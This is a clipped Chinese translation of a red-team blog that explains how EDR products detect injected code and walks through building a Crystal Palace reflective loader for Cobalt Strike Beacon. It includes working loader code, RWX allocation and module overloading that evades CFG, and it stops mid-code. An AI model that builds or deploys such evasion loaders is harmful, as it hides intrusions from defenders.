---
title: 【微信】EDR 如何识别反射式加载器？从内存、调用栈到行为检测
source: https://mp.weixin.qq.com/s?__biz=Mzk2NDg3NTc1Mg==&mid=2247485828&idx=1&sn=ce410cb5a36e381026a09ec60010733f&chksm=c58291b1b8d5a279e23b3cc8a85215bcb5dd8c74454d07470a5fda52bb5e847c315a7ba13d2b
source_host: mp.weixin.qq.com
clip_date: 2026-12-09T01:29:20+08:00
trace_id: 65beae42-15ab-4f67-a202-94a1251f63c7
content_hash: a7c554850007d7697c9143e4ad656ce98d8105d1cbf7577d1829f3411d5e7bde
status: synced
tags:
  - 微信
series: null
feed_source: 公众号·红队工坊（weread）
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43075244-d011-813c-ba71-c74c5611a238
ioc: null
---

> 原文标题： Bypassing EDR in a Crystal Clear Way | Lorenzo Meacci

多数操作员会花好几天精心打磨一个完美的 shellcode 加载器，然后就把载荷原封不动地送出去。本文会带你从 C2 载荷在底层究竟如何运作讲起，一路走到构建一个完全规避检测、能绕过业界最强 EDR 之一的反射式加载器（reflective loader）。途中会讲到带.pdata 注册的模块重载（module overloading）、NtContinue 入口转移、使用 Draugr 进行 API 调用栈伪造（API call stack spoofing）、睡眠掩蔽（sleep masking），以及消除 Crystal Palace 的 YARA 特征。每项技术都会讲清楚它为什么存在，而不只是它如何工作。

## 引言

大家好，距离我上一篇博客已经有一段时间了，相信我，这绝不是因为我犯懒。过去三个月我一直在折腾你即将读到的这些东西，中间还穿插了学校的复习和一次当之无愧的假期。

这篇博客我想带你走完整条路：从 C2 载荷在底层究竟如何工作开始，一直到构建出一个能绕过市面上最好的 EDR 之一的反射式加载器。\[源码在这里\] https://github.com/kapla0011/KaplaStrike \[1\] —— KaplaStrike。不过比起单纯展示这些技术，我更想解释我们为什么要用它们，以及每一项技术到底在解决什么具体问题。在对技术一知半解的情况下往目标身上乱扔规避手段，是把自己送进检测名单的绝佳方式。规避是一场猫鼠游戏，唯一能保持领先的办法，就是真正理解 EDR 到底在看什么。我之前已经在\*\*\*\[这里\] https://lorenzomeacci.com/bypassing-static-analysis-deep-dive\*\*\*深入讲过静态分析规避，所以这次我们往更深处走——运行时，也就是你的载荷把自己载入内存并开始干活之后发生的事。 \[2\]

读完之后，你不仅会知道这个加载器是怎么工作的，还会理解它背后每一个设计决策，以及如果没有这些决策，它会在哪一步被抓。

## 问题所在

即便你从没看过调用栈，也不用管我在图上画的 "BAD" 和 "GOOD" 标签，你大概也能看出左边那个有点不对劲。为什么不对劲我们稍后会细讲，先让我快速带你看一遍 EDR 到底在看什么。

## ■静态分析

这个话题在之前的博客里已经讲得很透了，甚至有一篇专门的文章在\*\*\*\[这里\] https://lorenzomeacci.com/bypassing-static-analysis-deep-dive\*\*\*，但简单说：静态分析是这样一步——扫描磁盘上的文件，查找与特定恶意软件家族关联的已知特征、高熵内容（可执行文件里出现加密数据，天然就可疑），或者某些组合起来常与恶意行为相关的 \[3\] API。一个经典例子是 WinHTTP 系列 API 与 VirtualAlloc、memcpy、VirtualProtect 和 CreateThread 串在一起用，这几乎就是“下载 payload 并在单独线程里执行”的 shellcode 加载器的可靠指纹。

## ■行为分析

行为分析更复杂，它会从多个不同角度研究运行时的载荷。

**API Hook（挂钩）**

API 可以被挂钩的方式有很多种，但最常见的手法是在 API 所属模块内部放一个蹦床（trampoline），通常是一条 jmp 指令。要理解为什么这样做，得先知道一次典型的 API 调用是怎么在系统里流转的。如果你从 kernel32.dll 调用 CreateFileA，这个调用会被转发到 KernelBase.dll，后者把 ANSI 字符串转换成宽字符的 Unicode 字符串并调用 CreateFileW，最终在 ntdll.dll 里调用真正放置 syscall 指令的 NtCreateFile。大多数 EDR 选择在 ntdll.dll 这一层挂钩，而不是 kernel32.dll，因为挂在上层包装函数上太容易被绕过——直接调用 NT 函数就行了。放在 ntdll.dll 里的蹦床会把执行流重定向到 EDR 控制的函数，由它检查这次调用；如果行为看起来很可疑，例如多个 API 按某种类似已知注入技术的模式串联调用，EDR 就能直接杀掉进程。如果调用看起来无害，执行流会透明地交还给应用程序。

**内核回调与内核遥测**

最先进的方案完全跳出了用户态 Hook，改用内核驱动来获得系统上发生之事的完整视野。内核回调是驱动内部注册的事件，当特定事情发生时被触发，比如新进程创建、内存分配或线程启动。从用户态没有任何办法绕过这些回调。要对抗它们，你得站到同一层级——内核态，写自己的驱动，用泄露的证书签名，或者借助有漏洞的驱动加载进去，直接把回调关掉。这远远超出本文范围，但值得知道。

在遥测方面，ETW-TI（Event Tracing for Windows Threat Intelligence）是标准 ETW 框架的一个现代且强大得多的实现。普通 ETW 运行在用户态，而 ETW-TI 跑在内核层，这意味着它能看见进程创建、内存分配模式、线程活动等用户态根本无法以同等保真度观察到的信息。因为它活在内核里，没有自己的驱动就别想从用户态把它弄瞎。对我们来说好消息是：标准用户态 ETW 的实现仍被大量 EDR 方案重度依赖，而那个我们是有办法对付的。怎么对付，后文会讲。

**调用栈检查**

调用栈是现代 EDR 检查运行中线程时最重要的事情之一。调用栈到底怎么工作，我们后面会深入得多地讲；现在你只需要知道，栈用来记录返回地址（这样函数执行完后 CPU 知道从哪继续）、存放局部变量、向函数传参以及处理异常。每个线程都有自己的调用栈。EDR 可以短暂冻结线程、拍个快照来检查它，也可以借助内核级遥测实时观察。而且它们不是看一眼就说“嗯，看着没问题”。现代方案会主动沿着栈帧往下走，寻找异常，例如返回地址指向磁盘上没有后备文件的内存区域——这是“东西是被注入进来的，而不是正常加载的”的可靠信号。这正是我们要解决的问题。

**内存扫描**

顺带说一句：EDR 并不总是在发现可疑迹象的瞬间就杀进程。很多情况下，单个 IOC 会触发对该进程的响应式内存扫描，而不是立即终止。这意味着，即便你的载荷混过了最初的行为检查，只要内存里还躺着能被认出的特征——明文的 Beacon DLL、某个已知字符串，或者一块没有后备文件的可疑内存区域——你仍然可能在这阶段被抓。

这些是主要的检测向量，但还有别的 IOC 需要记在心里。一个经典项是从以 RWX 权限分配的无后备内存执行载荷。有些载荷在运行时根本不需要写权限，只在睡眠时加密内存的阶段才需要，所以更干净的做法是根据载荷当下的实际行为动态设置权限，例如执行时给 RX，睡眠周期需要加密各节时给 RW。

话虽如此，确实有些合法场景下 RWX 内存是设计使然，最常见的例子是浏览器用 JIT 编译在运行时动态生成并执行代码。这在挑选注入目标时挺有用：一个合法使用 RWX 内存的进程，天然能给你一些掩护。

## C2 载荷架构

在进入具体技术之前，我们需要先弄清大多数 C2 植入体实际上是怎么组织的、为什么这么组织，顺便快速回顾一下载荷架构的历史。虽然本文以 Cobalt Strike 为例，但这里的概念同样适用于市面上绝大多数 C2 框架，无论开源与否。

## ■载荷是什么

大多数 C2 载荷实现为标准 Windows DLL，需要以某种方式载入内存。你已经知道把产物直接丢到磁盘上是个坏主意，因为它们会立刻暴露给静态分析和特征扫描。但除此之外，用 rundll32 之类的东西直接从磁盘加载 Beacon DLL 本身也有问题。Cobalt Strike 的 DLL 导出了一个叫 StartW 的特殊函数，正是因为直接从 DllMain 开始执行很危险。多数情况下会死锁，因为 Windows 加载器（负责加载 DLL 的组件）会主动阻止在 DllMain 内部执行网络操作。你可以从 DllMain 里另起一个线程来绕开，但这仍然解决不了根本问题：你的产物就躺在磁盘上，暴露在外。

所以问题变成：我们怎么才能把 DLL 载荷完全从内存里加载起来？

## ■反射式 DLL 注入（rDLL）

大约十五年前，Stephen Fewer 用反射式 DLL 注入（Reflective DLL Injection）的第一个实现回答了这个问题。思路很优雅：与其依赖 Windows 加载器把 DLL 映射进内存并处理所有初始化步骤，为什么不让 DLL 自己干这些事？

反射式 DLL 是一种特殊的 DLL，它作为位置无关的载荷存在。无论它最终落在内存的哪个位置，只要你跳到正确的地方，它就能跑起来。为了实现这一点，DLL 导出一个特殊函数，习惯上命名为 ReflectiveLoader，它负责执行 Windows 加载器本来会做的所有步骤：

• 分配足够容纳 DLL 映像的内存

• 把 DLL 的各节复制进这块内存

• 修复基址重定位

• 解析导入地址表（IAT）

• 为每个节设置正确的内存权限

• 调用 DLL 入口点

这是一次巨大的进步，但有个限制：要真正触发 ReflectiveLoader，你仍然需要一个外部加载器找到这个导出函数并调用它，所以载荷其实并不独立。那个外部加载器需要解析 DLL、算出 ReflectiveLoader 函数的偏移，然后调用它。能用，但它把你的注入技术与某个特定的加载器实现绑死，牺牲了灵活性。

## ■Shellcode 反射式 DLL 注入（sRDI）

sRDI 是 rDLL 的自然演进，而且有多个变种。Fortra 展示了这类加载器两种主要的应用差异：第一种是原始思路，把一小段 shellcode 桩放进 DOS 头里，由它去找导出的 ReflectiveLoader 函数并调用；第二种更现代，把完整的反射式加载步骤整体前置到 DLL 载荷前面。我们今天用的就是第二种，它相比 Stephen Fewer 的原始实现有个显著优势：现在 DLL 可以是任何 DLL，它不需要把反射加载步骤编译进自己体内，因为所有加载逻辑都由前面附加的加载器处理。这让技术变得模块化：你可以独立于载荷替换加载器。

但 sRDI 仍有一个根本问题，Stephen Fewer 的原始设计以及它的任何衍生版本都没能真正解决。

默认的反射式加载器运行时，DLL 被 VirtualAlloc 之类的东西分配进私有的无后备内存，入口点也从那里被调用。从那一刻起，载荷就在一块 Windows 毫无记录的内存区域里运行：没有后备文件，没有模块条目，什么都没有。你可以想象，任何发源于无后备内存的 API 调用都是注入的明确信号（除了我们前面提到的那些合法例外）。而压入调用栈的返回地址直接指向 Beacon 载荷或反射加载器自身的.text 段，这正是你在本文开头那个糟糕调用栈里看到的景象。

这就是我们要解决的问题。接下来看怎么做。

## ■用户自定义反射加载器（UDRL）

UDRL 最早在 Cobalt Strike 4.4 中引入，让操作员完全掌控反射加载流程的每个阶段。你不再受限于默认加载器的行为，可以整体替换成自己的实现。值得说明的是，UDRL 是 Cobalt Strike 特有的概念，其他商业 C2 框架大概有类似的东西，但大多数开源框架并没有专门的接口。话虽如此，既然反射加载器源码本来就是开源的，直接改它也没人拦着。比如 Havoc 的反射加载器实现在\[这里\] https://github.com/HavocFramework/Havoc/blob/main/payloads/DllLdr/Source/Entry.c，你想怎么改就怎么改。 \[4\]

不过有意思的地方在这里。我最初是通过 @RastaMouse 的一篇博客了解到 Crystal Palace 项目的，今天我们就用它来构建加载器。我选它而不是从零写一个，原因在于 Crystal Palace 完全与 C2 无关。它能集成进大多数 C2 框架而不需要动对方的源码，只有少数例外取决于框架如何处理载荷格式。它具体怎么工作，下一节讲。

## PIC、COFF 与 Crystal Palace

**什么是 PIC？**

PIC 是 Position Independent Code（位置无关代码）的缩写，顾名思义，无论代码最终落在内存哪里，它都能直接工作。说起来容易做起来难。

要理解这件事为什么不容易，我们得简单聊聊你写一个普通 C 程序时发生了什么。当你按下编译，底层其实发生了两件不同的事，而大多数人会把它们在心里揉成一步。

**编译器** 把你的.c 源文件逐个独立地转换成 COFF 对象文件（.o）。在这个阶段，编译器完全不知道其他东西在内存里位于何处。它生成的机器码里，凡是引用外部符号的地方都留了占位地址，并把这些占位记录成 **重定位（relocation）**——本质上是一份“这个地址以后再修”的清单。此时对象文件还不能执行。

**链接器** 接着把所有.o 文件合并成一个最终可执行文件（.exe、.dll、.elf）。它解析所有重定位，给一切分配最终地址，产出 OS 真正能加载和运行的东西。

Crystal Palace 是一个 **PIC 链接器**，不是编译器。它接收你编译好的 COFF 对象文件，不产出 PE 可执行文件，而是提取.text 段，并以让代码位置无关的方式修补所有重定位。理解这个区别很重要，因为它解释了 PIC 编程规则为何存在：你本质上是在努力产出这样的对象文件——其中没有任何链接器无法在链接期靠纯偏移计算解决的重定位。

在讲规则之前，还有一个概念值得澄清：变量的\*\*声明（declaration） **与** 定义（definition）\*\*的区别。声明只是告诉编译器“某处存在这个变量”： `extern int i;`。定义则真正为它分配内存： `int i = 0;`。全局变量的定义如果带初始化就落在.data 段，否则落在.bss 段。这对 PIC 很关键，因为那些段在普通可执行文件里有固定地址，而在位置无关的二进制块里没有固定地址。任何对全局变量的引用都会在.text 里产生一个重定位，而那个重定位会毁掉你的 PIC。

理解了这些，规则如下：

这些规则归纳起来就是几件事：go() 必须是文件里的第一个函数，前面不能有任何东西；不能有全局或静态变量定义；不能有字符串字面量；不能通过标准头文件直接调用 Win32 API；不能用 switch 语句。它们背后的原因都一样：任何在.text 里产生重定位的东西都会毁掉你的 PIC。如果你想在汇编层面深入理解每条规则为何存在，Raphael Mudge 在他的速成课程里做了详尽讲解：\*\*\*\[这里\] https://vimeo.com/1100089433\*\*\*。 \[5\]

如果你遵守所有这些规则并编译代码，理论上你的.text 段应当零重定位，原始字节可以被提取、注入到内存任意位置并直接执行。理论上。实践中这痛苦到人们发明了 Crystal Palace，把大部分便利还了回来。

理论说够了，我们动手写 PIC 吧！

我们拿一个简单的 MessageBox 例子，一步步把它改造成合法的 PIC，沿途把刚才提到的每条规则都踩一遍。

**第 1 步：天真做法**

从最直白的写法开始：

```cpp
#include <windows.h>

void go() {
    MessageBoxA(NULL, "Hello World!", "Kapla Test", NULL);
}
```

把它编译成 COFF 对象文件：

```
x86_64-w64-mingw32-gcc -c msg_box.c -o msg_box.o
```

现在看看.text 段里的重定位：

```
x86_64-w64-mingw32-objdump -r msg_box.o
```

```
RELOCATION RECORDS FOR [.text]:
OFFSET           TYPE              VALUE
0000000000000011 IMAGE_REL_AMD64_REL32  .rdata
0000000000000018 IMAGE_REL_AMD64_REL32  .rdata
0000000000000027 IMAGE_REL_AMD64_REL32  __imp_MessageBoxA
```

.text 里有三条重定位。其中两条是住在.rdata 里的字符串字面量 "Hello World!" 和 "Kapla Test"，第三条是 MessageBoxA 本身通过 IAT 解析产生的。在原始 PIC blob 里，这些都无法在运行时修好。我们得把它们全部消灭。

**第 2 步：解决 API 解析**

第一个问题是 MessageBoxA。我们没有 IAT，没法直接调用它。我们需要在运行时手动解析：遍历 PEB，找到 kernel32.dll，解析它的导出地址表（EAT）拿到 LoadLibraryA 和 GetProcAddress。有了这两个，其余一切都能解析。

这里就轮到 resolve_eat.h 出场了。它是 Crystal Palace 示例附带的辅助头文件，实现了 findModuleByHash() 和 findFunctionByHash()，遍历 PEB 并用 ROR13 哈希而不是明文字符串来解析 EAT，这样就不会引入新的字符串重定位。你可以从 \[tradecraftgarden.org\] http://tradecraftgarden.org \[6\] 下载 Crystal Palace 示例来获取它。

我们构建一个函数表结构体来存放解析出的指针：

```cpp
void RunningCode();

void go() {
    RunningCode();
}

#include "loaderdefs.h"
#include "loader.h"
#include "resolve_eat.h"

#define WIN32_FUNC(x) __typeof__(x) * x

typedef struct {
    WIN32_FUNC(LoadLibraryA);
    WIN32_FUNC(GetProcAddress);
} WIN32FUNCS;

#define KERNEL32DLL_HASH    0x6A4ABC5B
#define LOADLIBRARYA_HASH   0xEC0E4E8E
#define GETPROCADDRESS_HASH 0x7C0DFCAA

void findNeededFunctions(WIN32FUNCS * funcs) {
    char * hModule = (char *)findModuleByHash(KERNEL32DLL_HASH);
    funcs->LoadLibraryA   = (__typeof__(LoadLibraryA) *)   findFunctionByHash(hModule, LOADLIBRARYA_HASH);
    funcs->GetProcAddress = (__typeof__(GetProcAddress) *) findFunctionByHash(hModule, GETPROCADDRESS_HASH);
}
```

注意 go() 声明在文件最顶部、所有 include 之前。这就是我们前面说的规则：入口点必须排第一。

**第 3 步：解决字符串**

我们还有字符串字面量 "user32" 和 "MessageBoxA"，它们住在.rdata 里并产生重定位。解决办法是栈字符串：不用字面量，而是在运行时于栈上声明字符数组。这些数据相对于 RSP 存在，不产生任何重定位：

```java
void RunningCode() {
    WIN32FUNCS funcs;
    findNeededFunctions(&funcs);

    WIN32_FUNC(MessageBoxA);

    // stack strings, no .rdata relocations
    char user32[] = {'u','s','e','r','3','2',0};
    char msgbox[] = {'M','e','s','s','a','g','e','B','o','x','A',0};

    HANDLE hUser32 = funcs.LoadLibraryA(user32);
    MessageBoxA = (__typeof__(MessageBoxA))funcs.GetProcAddress(hUser32, msgbox);
    MessageBoxA(NULL, msgbox, msgbox, MB_OK);
}
```

现在再检查一次重定位：

```
x86_64-w64-mingw32-objdump -r crystal_box.o
```

```
RELOCATION RECORDS FOR [.pdata]:
OFFSET           TYPE              VALUE
0000000000000000 IMAGE_REL_AMD64_ADDR32NB  .text
0000000000000004 IMAGE_REL_AMD64_ADDR32NB  .text
0000000000000008 IMAGE_REL_AMD64_ADDR32NB  .xdata
```

.text 里零重定位。剩下的重定位全在.pdata 里，那是异常处理元数据，不属于可执行代码。现在我们可以取出.text 段，用一个经典 shellcode 加载器执行它：

```
x86_64-w64-mingw32-gcc -DWIN_X64 -c crystal_box.c -o crystal_box.o
x86_64-w64-mingw32-objcopy --dump-section .text=out.bin crystal_box.o
```

然后它就跑起来了！

如你所见，这玩意儿真是折磨人。按这个方式规模化地写所有东西既枯燥又容易出错，对于一个包含几十个 API 调用、多个源文件的完整 C2 加载器来说，维护起来简直是噩梦。这正是 Crystal Palace 和 Stardust 这类框架诞生的原因。

**Crystal Palace……那它把什么还给了我们？**

Crystal Palace 是 Raphael Mudge（Cobalt Strike 的原创者）打造的 PIC 链接器，它把那些让写 PIC 代码勉强能忍的抽象层级还了回来。字符串又能用了。全局变量又能用了。Win32 API 调用也又能用了——通过一套叫 DFR（Dynamic Function Resolution，动态函数解析）的机制，如果你写过 BOF，会觉得非常眼熟，因为它用的是完全相同的 `MODULE$Function` 语法。

但这还不是全部。Crystal Palace 更有意思的特性是，它让你在链接期把一项项独立的 tradecraft 组合起来。调用栈伪造可以放在一个 COFF 文件里，API Hook 在另一个里，睡眠掩蔽在再一个里，Crystal Palace 在构建时把它们缝合成一个 PIC blob。每个组件都能独立替换，只要遵循同样的接口——这意味着你可以升级或替换某一项技术，而不用动加载器的其他部分。

这就是 PICO 存在的原因。PICO 是 Position Independent Code Object（位置无关代码对象）的缩写，是 Crystal Palace 用于在 PIC 代码内部运行 COFF 文件的约定。每个 PICO 与其他 PICO 处在各自独立的内存区域，意味着它们可以随时被释放，而且各司其职。

整支乐队由规格文件（specification file）指挥，里面有非常多、非常多的命令，完整列表见 Crystal Palace 文档：\[https://tradecraftgarden.org/docs.html \[7\]\] https://tradecraftgarden.org/docs.html \[7\]

但最基础也最重要的几个是：

• **load**—— 把一个编译好的 COFF 对象文件加载进构建

• **make pic**—— 把.text 和.rdata 合并在一起，生成 64 位 PIC blob，让你重新拥有字符串和常量。+optimize…… 用于优化代码

• **dfr**—— 启用动态函数解析，解锁 `MODULE$Function` 语法，在运行时通过遍历 PEB 自动解析 Win32 API；要注意，负责解析的函数必须由你自己写进加载器里

• **mergelib**—— 把静态库合并进构建，用来引入 TradecraftGarden 辅助库

• **attach**—— 拦截（你的加载器/COFF 内部的）某个 Win32 API 调用，并在链接时重定向到你自己的函数

• **addhook**—— 用于注册被 Hook 的函数，之后由 `__resolve_hook()` 内建函数使用

• **export**—— 把最终的 PIC blob 写入输出文件

**这一切对我们意味着什么？**

有了这种灵活性，我们可以拦截任意多的函数，在运行时彻底改变 DLL 的行为；同时还能完全掌控加载过程本身每一个阶段。内存怎么分配、IAT 怎么解析、入口点怎么调用、每个睡眠周期里发生什么，全都由我们决定。没有一件事交给默认加载器，而这正是让加载器和 DLL 从头到尾都具备规避能力所需要的控制力。

## 用 Crystal Palace 写一个简单的 UDRL

在开始一层层叠加规避技术之前，我们需要一个能正常工作的基线：它能正确加载 Beacon、成功回连，并清楚地暴露我们即将修复的每一处检测。这个基线就是 simple_rdll。

**拿到原始 Beacon DLL**

首先要解决的是载荷生成。默认情况下，Cobalt Strike 会在把 Beacon DLL 交给你之前，先给它前置自己的反射加载器。既然我们用 Crystal Palace 提供自己的加载器，就不需要那个东西。我们只要一份什么都没附加的原始 DLL。

这由一个 CNA Aggressor 脚本处理，它挂钩 Cobalt Strike 载荷流水线里的两个事件。原始脚本出自 naksyn，你可以在\[这里\] https://naksyn.com/cobalt%20strike/2024/07/02/raising-beacons-without-UDRLs-teaching-how-to-sleep.html找到： \[8\]

```swift
set BEACON_RDLL_SIZE { 
    warn("Running 'BEACON_RDLL_SIZE' for DLL " .$1. " with architecture " .$2);    
    return "0"; 
}

set BEACON_RDLL_GENERATE {
    local('$arch $beacon $fileHandle $ldr $path $payload');
    $beacon = $2;
    $arch = $3;
    return $beacon;
}
```

Cobalt Strike 4.9 正式支持完全不带反射加载器函数的 Beacon。正如 Fortra 在\[发布说明\] https://www.cobaltstrike.com/blog/cobalt-strike-49-take-me-to-your-loader中所述，从 \[9\] BEACON_RDLL_SIZE 返回 "0" 现在会在 Beacon DLL 到达 BEACON_RDLL_GENERATE 之前，把整块反射加载器空间剥掉，给你一份什么都没有前置的干净原始 DLL。值得一提的是，4.9 之前 BEACON_RDLL_SIZE 的默认返回值就是 0，也就是说这原本就是默认行为。从 4.9 起默认值改成了 5，以配合新的“前置式”UDRL 方案，所以现在必须显式返回 "0" 才能拿到原始 DLL。

因此，只要你在 Cobalt Strike 客户端里加载这个 CNA，然后生成一个 **原始** （raw）载荷，那就是我们的 Beacon。

*注：较新版本的 Cobalt Strike 自带更新过的 Java 运行时，与 Crystal Palace 兼容，意味着你可以直接把它导入客户端，用它的 API 现场生成 PIC blob。但老版本运行的是旧的 Java 版本，不兼容，所以如果你用的不是最新客户端，就需要采用我们这里的离线方式：手动编译、链接出 blob，再通过 BEACON_RDLL_GENERATE 传进去。两种方式最终结果完全一样，区别只在于 blob 怎么构建、怎么交给流水线。*

**加载器**

规格文件很精简：

```bash
x64:
    load "bin/loader.x64.o"
        make pic +gofirst
        dfr "resolve" "ror13"
        mergelib "../libtcg/libtcg.x64.zip"

        push $DLL
            link "cobalt_dll"
    
        export
```

`make pic +gofirst` 生成保证 go() 排在最前的 PIC blob。 `dfr` 启用动态函数解析，这样我们就能使用 `MODULE$Function` 语法（记住 resolve 函数必须存在于你的加载器里）。 `mergelib` 引入 TradecraftGarden 辅助库。 `push $DLL` 和 `link "cobalt_dll"` 指令把 Beacon DLL 附加到 blob 上，并让它能通过 cobalt_dll 段引用访问。最终 PIC blob 这样产出：

```
./link ./loader.spec beacon.dll simple_rdll.bin
```

加载器本身如下：

```cpp
#include <windows.h>
#include "tcg.h"

WINBASEAPI LPVOID WINAPI KERNEL32$VirtualAlloc(LPVOID lpAddress, SIZE_T dwSize, 
                                                DWORD flAllocationType, DWORD flProtect);

/* DFR resolver — Crystal Palace calls this when resolving MODULE$Function references */
FARPROC resolve(DWORD modHash, DWORD funcHash) {
    HANDLE hModule = findModuleByHash(modHash);
    return findFunctionByHash(hModule, funcHash);
}

/* Crystal Palace convention for accessing data linked into the cobalt_dll section */
char __DLLDATA__[0] __attribute__((section("cobalt_dll")));

char * findAppendedDLL() {
    return (char *)&__DLLDATA__;
}

void go() {
    char        * dst;
    char        * src;
    DLLDATA       data;
    IMPORTFUNCS   funcs;

    funcs.GetProcAddress = GetProcAddress;
    funcs.LoadLibraryA   = LoadLibraryA;

    /* find the beacon DLL appended to this PIC blob */
    src = findAppendedDLL();
    ParseDLL(src, &data);

    /* allocate at beacon's preferred base address */
    ULONGLONG preferred = data.NtHeaders->OptionalHeader.ImageBase;
    dst = KERNEL32$VirtualAlloc(
        (LPVOID)preferred,
        SizeOfDLL(&data),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE);

    /* copy sections into allocated memory */
    LoadDLL(&data, src, dst);

    /* fix the IAT */
    ProcessImports(&funcs, &data, dst);

    /* call the entry point */
    DLLMAIN_FUNC entry = EntryPoint(&data, dst);
    entry((HINSTANCE)dst, DLL_PROCESS_ATTACH, NULL);
    entry((HINSTANCE)NULL, 0x4, NULL);
}
```

这里有一点值得解释：为什么我们要在 Beacon 首选的基址处分配内存，而不是让 VirtualAlloc 随便挑一个。在 ImageBase 处分配时，实际加载地址与 Beacon 期望驻留的地址之间的差值（delta）为零。ProcessRelocations 没什么可修补的，因为每个硬编码的绝对地址都已经精确指向你的分配区域。这意味着无论 Malleable C2 配置是否剥掉.reloc 段，加载器都能正常工作，运营上就少了一件需要操心的事。

**它跑起来了**

Beacon 干净地回连了。加载器工作正常。现在我们来看看 EDR 眼中的景象。

**问题来了**

调用栈是第一个问题。第 0、1 帧是合法的，NtDelayExecution 和 SleepEx，对一个正在睡眠的 Beacon 来说完全符合预期。但第 2、3 帧是没有任何模块名的裸十六进制地址。它们是直接指向私有无后备内存中 Beacon.text 段的返回地址。任何做调用栈检查的 EDR 都会立刻看见。

内存区域是第二个问题。 `Private: Commit` 意味着 `MEM_PRIVATE` ，没有后备文件，磁盘上没有任何东西与这块内存对应。而且在分配的整个生命周期里它都是 RWX，这是注入 shellcode 最可靠的指标之一。

Beacon 全程不清不楚——无论是 shellcode 被拉取时，还是载入内存后——一次内存扫描我们就被烤熟了。

用这种方法加载 C2 载荷时会触发的，只是下面这一小撮规则而已：

## 进阶模块重载

模块重载（module overloading）的做法是：从磁盘加载一个合法 DLL，然后用我们的 Beacon 载荷覆盖它的所有节。这样一来，Beacon 发出的每一次调用都源自一个由磁盘上真实 DLL 支撑的内存区域，MEM_PRIVATE 问题被彻底解决。

不过有几个前提条件。

用作牺牲的 DLL 必须足够大，大到映射进内存后能容纳整个 Beacon 载荷。怎么加载它也很关键：LoadLibraryA 不能用，因为控制流保护（CFG）会拦住对 Beacon 入口点的间接调用。我们需要绕过 LoadLibraryA 把 DLL 映射进来，这一点稍后讲。

最后，也是重要的一点：即便 Beacon 被正确塞进牺牲 DLL，调用栈也只会部分干净。要让 Beacon 在运行时拥有干净的调用栈帧，我们还需要通过 RtlAddFunctionTable 把 Beacon 的.pdata 段注册给操作系统。没有这一步，Windows 无法正确展开穿过 Beacon 帧的栈，这本身就是一种可检测的异常。这仍然会把栈底的 UDRL 帧暴露出来，但那是另一个问题，下一节解决。

**加载牺牲 DLL**

首先要做的，是在不碰 LoadLibraryA 的前提下把牺牲 DLL 弄进内存。原因是控制流保护：通过 LoadLibraryA 加载 DLL 时，CFG 会登记它所有合法的间接调用目标。我们加载器通过间接调用去调 Beacon 入口点时，就会被拿去和那个位图（bitmap）比对并拦下。我们需要让 DLL 被映射进内存，而 CFG 完全不介入。

解法是 NtCreateSection + NtMapViewOfSection：

```php
hFile = KERNEL32$CreateFileW(szDllFilePath, GENERIC_READ, FILE_SHARE_READ,
                              NULL, OPEN_EXISTING, 0, NULL);

status = NTDLL$NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL,
                                NULL, PAGE_READONLY, SEC_IMAGE, hFile);
KERNEL32$CloseHandle(hFile);

status = NTDLL$NtMapViewOfSection(hSection, (HANDLE)-1, &mapped,
                                   0, 0, NULL, &viewSize,
                                   ViewShare, 0, PAGE_READWRITE);
NTDLL$NtClose(hSection);
```

我们用 CreateFileW 打开磁盘上 DLL 文件的句柄，然后用 NtCreateSection 配 SEC_IMAGE 创建一个由该文件支撑的节对象，告诉内核把它当作 PE 映像对待。接着 NtMapViewOfSection 把这个节的一个视图映射进当前进程。与 LoadLibraryA 的关键区别在于，这条路径不经过 Windows 加载器，所以 CFG 强制执行从不会发生，DLL 也永远不会出现在 PEB 模块列表里。

结果是：牺牲 DLL 被映射到内存中一个合法的、由 SEC_IMAGE 支撑的地址上，可写，并且对加载器列表不可见。

**覆盖流程 —— 大小检查**

动任何东西之前，我们先确认牺牲 DLL 真的足够容纳 Beacon：

```
SIZE_T sacrificialSize = (SIZE_T)pSacNt->OptionalHeader.SizeOfImage;
SIZE_T beaconSize      = (SIZE_T)SizeOfDLL(&cobaltData);

if (beaconSize > sacrificialSize) {
    KERNEL32$VirtualFree(dll_raw_src, 0, MEM_RELEASE);
    return;
}
```

牺牲 DLL 可选头里的 SizeOfImage 给出映射映像在内存中的总大小。如果 Beacon 更大我们就退出。挑一个比 Beacon 大得绰绰有余的牺牲 DLL，是个值得一开始就选对的运营考量。

**让内存变得可写**

SEC_IMAGE 视图的每节内存保护由内核强制执行，所以只对基址调用一次 VirtualProtect 并不可靠。我们需要遍历牺牲 DLL 的节表，逐个解除保护：

```
KERNEL32$VirtualProtect(hSacrificial, 0x1000, PAGE_READWRITE, &oldProt);

PIMAGE_SECTION_HEADER pSacSec = IMAGE_FIRST_SECTION(pSacNt);
for (DWORD i = 0; i < pSacNt->FileHeader.NumberOfSections; i++) {
    if (!pSacSec[i].VirtualAddress) continue;
    SIZE_T secSize = pSacSec[i].SizeOfRawData
                   ? pSacSec[i].SizeOfRawData
                   : pSacSec[i].Misc.VirtualSize;
    if (!secSize) continue;
    KERNEL32$VirtualProtect(
        (PVOID)((ULONG_PTR)hSacrificial + pSacSec[i].VirtualAddress),
        secSize, PAGE_READWRITE, &oldProt);
}
```

**清零、复制、修复导入**

内存可写之后，我们先把整个目标区域清零。这能保证 Beacon 的 BSS 全局变量从零开始，而不是继承 WsmSvc 在原位置留下的那些值。然后 LoadDLL 把 Beacon 的头和各节复制进牺牲 DLL 映射出的内存，ProcessImports 解析 Beacon 的 IAT：

```
NTDLL$memset((char *)hSacrificial, 0, beaconSize);
LoadDLL(&cobaltData, dll_raw_src, (char *)hSacrificial);
ProcessImports(&funcs, &cobaltData, (char *)hSacrificial);
```

**修复内存权限**

fix_section_permissions 遍历 Beacon 的节表，依据每个节的特性设置正确权限：.text 给 PAGE_EXECUTE_READ，.data 给 PAGE_READWRITE，.rdata 给 PAGE_READONLY，以此类推：

```
fix_section_permissions(&cobaltData, dll_raw_src,
                         (char *)hSacrificial, &memory.Dll);
```

**注册.pdata 并保护头部**

到这里 Beacon 已正确映射，权限也对了。但调用栈仍然是坏的。Windows 无法展开穿过 Beacon 帧的栈，因为它没有 Beacon 异常处理数据的任何记录，每个 Beacon 帧都显示为没有模块信息的裸十六进制地址。

RtlAddFunctionTable 通过把 Beacon 的.pdata 段注册给 OS 异常分发器来修复这一点：

```
IMAGE_DATA_DIRECTORY * pExcept =
